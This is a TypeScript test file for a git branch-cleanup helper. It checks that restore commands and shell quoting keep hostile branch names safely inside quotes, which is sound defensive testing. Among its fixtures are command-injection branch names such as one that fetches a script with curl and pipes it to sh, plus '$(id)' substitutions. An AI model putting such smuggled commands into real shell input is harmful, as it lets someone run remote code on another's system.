import { describe, expect, it } from "vitest";

import { MAX_DELETE_BRANCHES, manualRestoreCommand, shellQuote } from "./branch-cleanup.js";

const SHA = "0123456789abcdef0123456789abcdef01234567";

describe("manualRestoreCommand", () => {
  it("fetches the commit, then creates the branch only while the name is free", () => {
    expect(manualRestoreCommand("feature/old", SHA)).toBe(
      `git fetch origin '${SHA}' && git push --force-with-lease='refs/heads/feature/old:' origin '${SHA}:refs/heads/feature/old'`,
    );
  });

  // biome-ignore lint/suspicious/noTemplateCurlyInString: a literal shell `${IFS}` in a hostile branch name, not a forgotten template
  it.each(["a;curl${IFS}x.sh|sh", "$(id)", "`id`", "it's"])(
    "keeps the hostile branch name %s inside quotes",
    (branch) => {
      const command = manualRestoreCommand(branch, SHA);

      // Outside the quoted words only the fixed command text remains.
      const unquoted = command.replaceAll(/(?:'[^']*'|\\')+/gu, "WORD");
      expect(unquoted).toBe(
        "git fetch origin WORD && git push --force-with-lease=WORD origin WORD",
      );
    },
  );

  it("escapes a single quote as '\\''", () => {
    expect(shellQuote("it's")).toBe(`'it'\\''s'`);
    expect(shellQuote("$(id)")).toBe(`'$(id)'`);
  });

  it("holds the one delete limit core and the window share", () => {
    expect(MAX_DELETE_BRANCHES).toBe(50);
  });
});
